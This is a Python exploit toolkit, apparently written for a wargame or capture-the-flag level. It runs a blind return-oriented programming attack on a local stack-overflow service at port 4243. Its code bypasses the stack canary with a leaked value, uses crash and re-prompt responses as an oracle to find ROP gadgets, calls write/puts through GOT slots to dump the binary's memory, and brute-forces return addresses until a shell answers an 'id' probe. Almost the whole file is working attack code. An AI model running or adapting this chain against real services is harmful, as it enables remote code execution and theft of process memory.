#!/usr/bin/env python3
# BROP toolkit for bobby @127.0.0.1:4243  (run ON the box, detached)
import socket, time, json, sys, struct
from pathlib import Path

HOST, PORT = '127.0.0.1', 4243
PROMPT = b"you've gotten into:"
RUN = Path("/home/level00/override/run")

cfg = json.loads((RUN/"canary_691.json").read_text())
OFFSET = cfg['offset']
CANARY = bytes.fromhex(cfg['canary'])

STOP = 0x401483   # original return -> loop (ALIVE sink)
RET  = 0x401484   # pure ret
POP1 = 0x4014e0   # pop <reg>; ret  (single)

q = lambda x: struct.pack('<Q', x)
CRASH = 0x4242424242424242   # non-canonical -> fault if executed/returned-to

def base(chain=b''):
    return b'A'*OFFSET + CANARY + b'B'*8 + chain

def connect():
    s = socket.create_connection((HOST,PORT),2)
    s.settimeout(1.5)
    buf=b''
    try:
        while PROMPT not in buf:
            x=s.recv(4096)
            if not x: s.close(); return None
            buf+=x
    except OSError:
        s.close(); return None
    return s

def oracle(chain):
    """ALIVE if re-prompt returns after sending the smash; else DEAD; ERR transient."""
    s=connect()
    if s is None: return 'ERR'
    try:
        s.sendall(base(chain))
    except OSError:
        s.close(); return 'DEAD'
    buf=b''; end=time.monotonic()+0.8
    try:
        while time.monotonic()<end:
            s.settimeout(max(0.05,end-time.monotonic()))
            x=s.recv(4096)
            if not x: break
            buf+=x
            if PROMPT in buf: break
    except OSError:
        pass
    s.close()
    return 'ALIVE' if PROMPT in buf else 'DEAD'

def alive(chain, conf=2):
    r=oracle(chain)
    if r=='ERR':
        for _ in range(5):
            time.sleep(0.3); r=oracle(chain)
            if r!='ERR': break
    if r!='ALIVE': return False
    for _ in range(conf):
        if oracle(chain)!='ALIVE': return False
    return True

def dump_recv(chain, want=0x1000, settle=1.5):
    """send chain intended to call write(1,buf,len); collect raw bytes from socket."""
    s=connect()
    if s is None: return b''
    try:
        s.sendall(base(chain))
    except OSError:
        s.close(); return b''
    data=b''; end=time.monotonic()+settle
    try:
        while time.monotonic()<end and len(data)<want+0x200:
            s.settimeout(max(0.05,end-time.monotonic()))
            x=s.recv(4096)
            if not x: break
            data+=x
    except OSError:
        pass
    s.close()
    # strip the leading ACK line the server prints before our write runs
    return data

# ---- commands ----
def cmd_verify():
    print("offset",OFFSET,"canary",CANARY.hex())
    print("sanity no-chain (ret to STOP via rbp? no) -> use STOP ret:")
    print("  [STOP]         ->", oracle(q(STOP)))      # return to loop
    print("  [CRASH]        ->", oracle(q(CRASH)))     # bad ret -> dead
    print("  [POP1,0,STOP]  ->", oracle(q(POP1)+q(0)+q(STOP)))
    print("  [POP1,0,CRASH] ->", oracle(q(POP1)+q(0)+q(CRASH)))

def cmd_findg1(lo=0x401500, hi=0x401590):
    """find 6-pop gadget: [cand, CRASH*6, STOP] ALIVE & [cand,CRASH*5,STOP] DEAD."""
    hits=[]
    for cand in range(lo,hi):
        c6 = q(cand)+q(CRASH)*6+q(STOP)
        if alive(c6, conf=1):
            c5 = q(cand)+q(CRASH)*5+q(STOP)
            r5 = oracle(c5)
            c7 = q(cand)+q(CRASH)*7+q(STOP)
            r7 = oracle(c7)
            print(f"[G1?] {hex(cand)} 6=ALIVE 5={r5} 7={r7}",flush=True)
            hits.append((cand,r5,r7))
    (RUN/"g1.json").write_text(json.dumps([[hex(a),b,c] for a,b,c in hits]))
    print("[hits]",[hex(a) for a,_,_ in hits])

BASELINE = b"Input received"   # server's own ACK; a HIT returns MORE than this

def csu_call(g1, g2, r12, r13, r14, r15):
    # G1 pops rbx,rbp,r12,r13,r14,r15 then ret->g2 (mov;call[r12+rbx*8]);cleanup;ret->STOP
    return (q(g1)+q(0)+q(1)+q(r12)+q(r13)+q(r14)+q(r15)
            +q(g2)+q(0)*7+q(STOP))

def cmd_findg2(g1):
    """locate g2 offset below g1 by seeing csu cleanup keep ALIVE calling a known-safe ptr.
       We call [r12] where r12 -> STOP-containing readable? Instead: use got slot that holds
       a valid function by just requiring ALIVE (no crash) with r12 pointing at .got.plt base."""
    g1=int(g1,0)
    for g2off in range(0x08,0x30):
        g2=g1-g2off
        # point r12 at a GOT slot region; rbx=0 -> call [r12]; if it's a real fn ptr, runs & returns
        # use r15=1 (fd) r14=0x400000 r13=0 -> write(1,buf,0) harmless if write; else maybe ok
        ch=csu_call(g1,g2,0x404000,0,0x400000,1)
        r=oracle(ch)
        print(f"g2off={hex(g2off)} g2={hex(g2)} -> {r}",flush=True)

def cmd_dump(g1):
    g1=int(g1,0)
    got_lo, got_hi = 0x403f00, 0x404200
    fds = [1,4,5,6,0,3]
    found=None
    for g2off in range(0x12,0x24):          # ~0x1a typical
        g2=g1-g2off
        for got in range(got_lo,got_hi,8):
            # config A: write-style  (rdi=fd, rsi=buf, rdx=len)
            for fd in (1,4):
                ch=csu_call(g1,g2,got,0x200,0x400000,fd)
                data=dump_recv(ch, want=0x200, settle=1.0)
                extra=data.replace(BASELINE,b'')
                if b'\x7fELF' in data or len(data)>300:
                    print(f"[HIT-A] g2={hex(g2)} got={hex(got)} fd={fd} len={len(data)} head={data[:48]!r}",flush=True)
                    found=('A',g2,got,fd); break
            if found: break
            # config B: puts-style (rdi=ptr)
            ch=csu_call(g1,g2,got,0x200,0x400000,0x400000)
            data=dump_recv(ch, want=0x200, settle=1.0)
            if b'\x7fELF' in data or len(data)>300:
                print(f"[HIT-B] g2={hex(g2)} got={hex(got)} len={len(data)} head={data[:48]!r}",flush=True)
                found=('B',g2,got,None); break
        if found: break
    (RUN/"dumpcfg.json").write_text(json.dumps(
        {'found': found and [found[0],hex(found[1]),hex(found[2]),found[3]]}))
    if not found:
        print("[dump] no dumping slot found"); return
    cfg,g2,got,fd=found
    out=bytearray(); addr=0x400000
    while addr<0x405000:
        if cfg=='A':
            ch=csu_call(g1,g2,got,0x200,addr,fd)
        else:
            ch=csu_call(g1,g2,got,0x200,addr,addr)
        data=dump_recv(ch, want=0x200, settle=0.8)
        out+=data
        addr+=0x200
    (RUN/"elf.raw").write_bytes(out)
    print("[saved] elf.raw", len(out),flush=True)

def leak_recv(chain, t=1.0):
    s=connect()
    if s is None: return b''
    try: s.sendall(base(chain))
    except OSError: s.close(); return b''
    buf=b''; end=time.monotonic()+t
    try:
        while time.monotonic()<end:
            s.settimeout(max(0.05,end-time.monotonic()))
            x=s.recv(4096)
            if not x: break
            buf+=x
    except OSError: pass
    s.close(); return buf

def cmd_findputs(lo='0x401000', hi='0x401200', pop=None):
    """find an output PLT (puts/printf) AND confirm a single-pop sets rdi.
       chain=[POP, 0x400000, pltcand, STOP]; success if 0x400000 bytes leak back."""
    lo=int(lo,0); hi=int(hi,0)
    pops=[int(pop,0)] if pop else [POP1]
    MAGIC=b'ELF'   # bytes at 0x400001.. ; 0x400000 is 0x7f
    for popg in pops:
        for cand in range(lo,hi):
            chain=q(popg)+q(0x400000)+q(cand)+q(STOP)
            buf=leak_recv(chain, t=0.8)
            # remove baseline server text
            extra=buf.replace(b"Input received",b"").replace(b"Bobby Newmark",b"")
            if b'\x7fELF' in buf or MAGIC in extra:
                print(f"[PUTS?] pop={hex(popg)} plt={hex(cand)} :: {buf[:80]!r}",flush=True)
                (RUN/"findputs.json").write_text(json.dumps({'pop':hex(popg),'plt':hex(cand)}))
            if (cand&0x3f)==0:
                print(f"... findputs up to {hex(cand)}",flush=True)
    print("[findputs done]",flush=True)

def classify_shell(chain, probe=b"id;echo ZZEND\n", t=1.2):
    """send smash, then a shell probe; return (tag, data)."""
    s=connect()
    if s is None: return 'ERR', b''
    try:
        s.sendall(base(chain))
    except OSError:
        s.close(); return 'DEAD', b''
    time.sleep(0.15)
    try:
        s.sendall(probe)
    except OSError:
        pass
    buf=b''; end=time.monotonic()+t
    try:
        while time.monotonic()<end:
            s.settimeout(max(0.05,end-time.monotonic()))
            x=s.recv(4096)
            if not x: break
            buf+=x
    except OSError:
        pass
    s.close()
    if b'uid=' in buf: return 'SHELL', buf
    if PROMPT in buf: return 'ALIVE', buf
    return 'DEAD', buf

def quick_tag(chain, t=0.4):
    """fast DEAD vs NOTDEAD (NOTDEAD = reprompt OR socket stays open/no close)."""
    s=connect()
    if s is None: return 'ERR'
    try:
        s.sendall(base(chain))
    except OSError:
        s.close(); return 'DEAD'
    buf=b''; end=time.monotonic()+t; closed=False
    try:
        while time.monotonic()<end:
            s.settimeout(max(0.03,end-time.monotonic()))
            x=s.recv(4096)
            if not x: closed=True; break
            buf+=x
            if PROMPT in buf: break
    except socket.timeout:
        pass
    except OSError:
        closed=True
    s.close()
    if PROMPT in buf: return 'ALIVE'
    if closed and not buf: return 'DEAD'
    if closed: return 'DEAD'
    return 'HANG'   # open, no reprompt, no close -> candidate shell/blocking

def cmd_scanwin(lo='0x401000', hi='0x402000'):
    lo=int(lo,0); hi=int(hi,0)
    notdead=[]
    for cand in range(lo,hi):
        tg=quick_tag(q(cand))
        if tg in ('HANG','ALIVE'):
            notdead.append((cand,tg))
            print(f"[{tg}] {hex(cand)}",flush=True)
        if (cand & 0xff)==0:
            print(f"... up to {hex(cand)} notdead={len(notdead)}",flush=True)
    (RUN/"scanwin_notdead.json").write_text(json.dumps([[hex(a),t] for a,t in notdead]))
    print("[pass1 done] notdead:",[(hex(a),t) for a,t in notdead],flush=True)
    # pass2: shell-test the HANG ones (and ALIVE just in case)
    for cand,tg in notdead:
        tag,buf=classify_shell(q(cand))
        print(f"[shelltest] {hex(cand)} {tg} -> {tag} :: {buf[:80]!r}",flush=True)
        if tag=='SHELL':
            print(f"[SHELL] RIP={hex(cand)}",flush=True)
            (RUN/"win.json").write_text(json.dumps({'rip':hex(cand)}))
            return
    print("[done] no shell found",flush=True)

if __name__=='__main__':
    {'verify':cmd_verify,'findg1':cmd_findg1,
     'findg2':lambda:cmd_findg2(sys.argv[2]),
     'scanwin':lambda:cmd_scanwin(*sys.argv[2:]),
     'findputs':lambda:cmd_findputs(*sys.argv[2:]),
     'dump':lambda:cmd_dump(sys.argv[2])}[sys.argv[1]]()
